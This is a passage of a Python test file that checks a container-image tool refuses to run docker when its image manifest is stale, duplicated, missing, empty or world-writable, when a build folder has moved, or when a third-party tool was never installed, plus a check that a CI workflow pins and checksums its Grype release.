        images.ready("box", tmp_path, daemon=daemon)
    assert not [args for args in seen if args[0] in ("build", "pull", "load")], seen


@pytest.mark.parametrize("case", ["older hash", "twice", "no manifest", "empty", "open folder"])
def test_ready_on_knight_re_refuses_before_any_docker_command_when_the_manifest_does_not_name_the_image_once(tmp_path, monkeypatch, case):
    # Read on the Mac first: an image exported from another state of the folder, a tar named twice, or a manifest
    # missing, empty or in a folder another account may write is refused with no question to the guest.
    full, wanted = _re_box(monkeypatch, tmp_path, lines=[])
    manifest = tmp_path / "knight-re-images" / "manifest"
    line = f"{'a' * 64}  {images._net_file(wanted)}  {IMAGE_ID}\n"
    old = f"{'a' * 64}  {images._net_file('knight-box:' + '0' * 16)}  {IMAGE_ID}\n"
    why = {"older hash": f"knight-re's manifest names no {images._net_file(wanted)} for {wanted}; run knight re images export",
           "twice": f"knight-re's manifest names {images._net_file(wanted)} 2 times; run knight re images export",
           "no manifest": f"{manifest} is missing; run knight re images export, then sandbox/vm/knight-re.sh build",
           "empty": f"{manifest} names no image; run knight re images export, then sandbox/vm/knight-re.sh build",
           "open folder": f"{manifest.parent} is refused: it is writable by its group or by everyone"}[case]
    if case == "older hash":
        manifest.write_text(old)
    elif case == "twice":
        manifest.write_text(line + line)
    elif case == "no manifest":
        manifest.unlink()
    elif case == "open folder":
        manifest.write_text(line)
        manifest.parent.chmod(0o770)
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **k: pytest.fail(f"a docker command ran: {cmd!r}"))
    with pytest.raises(images.ImageError, match=RE_REFUSED + r"box cannot be used there: " + re.escape(why)):
        images.ready("box", tmp_path, daemon=daemons.Daemon("knight-re", RE_DAEMON))


def test_a_folder_that_moved_after_the_call_was_bound_is_refused_on_knight_re_before_its_manifest_is_read(tmp_path, monkeypatch):
    full, wanted = _re_box(monkeypatch, tmp_path, lines=["not a manifest line\n"])
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **k: pytest.fail(f"a docker command ran: {cmd!r}"))
    with pytest.raises(images.SourceMoved, match=r"^build folder box changed after the call's exec_sha256 was taken"):
        images.ready("box", tmp_path, daemon=daemons.Daemon("knight-re", RE_DAEMON), bound=images.build_ref("box", "0" * 64))


def test_a_third_party_image_on_knight_re_is_held_to_its_install_record_too(tmp_path, monkeypatch):
    # The manifest and knight-re agree, but this machine never installed the tool at this hash, so nothing runs.
    (_bake_box(tmp_path) / "tool.lock").write_text("tool: box\n")
    assert images.third_party("box", tmp_path)
    full, wanted = _re_box(monkeypatch, tmp_path)
    _re_holds(monkeypatch, wanted, held=IMAGE_ID, label=full)
    with pytest.raises(images.NotInstalled, match=r"knight tools install"):
        images.ready("box", tmp_path, daemon=daemons.Daemon("knight-re", RE_DAEMON))


def test_the_arm64_check_pins_the_grype_release_knight_pins_for_linux_arm64():
    # The images that build on linux/arm64 alone are scanned on an arm64 runner, with the
    # Grype release imagescan pins for that platform, from the same release's checksums file.
    steps = yaml.safe_load((REPO / ".github" / "workflows" / "tool-freshness.yml").read_text())["jobs"]["check-arm64"]["steps"]
    step = next(s for s in steps if s.get("name", "").startswith("Install Grype"))
    assert (step["env"]["VERSION"], step["env"]["SHA256"]) == (imagescan.GRYPE_VERSION, imagescan.GRYPE_SHA256["linux_arm64"])
    assert 'grype_${VERSION}_linux_arm64.tar.gz' in step["run"] and 'sha256sum -c -' in step["run"]
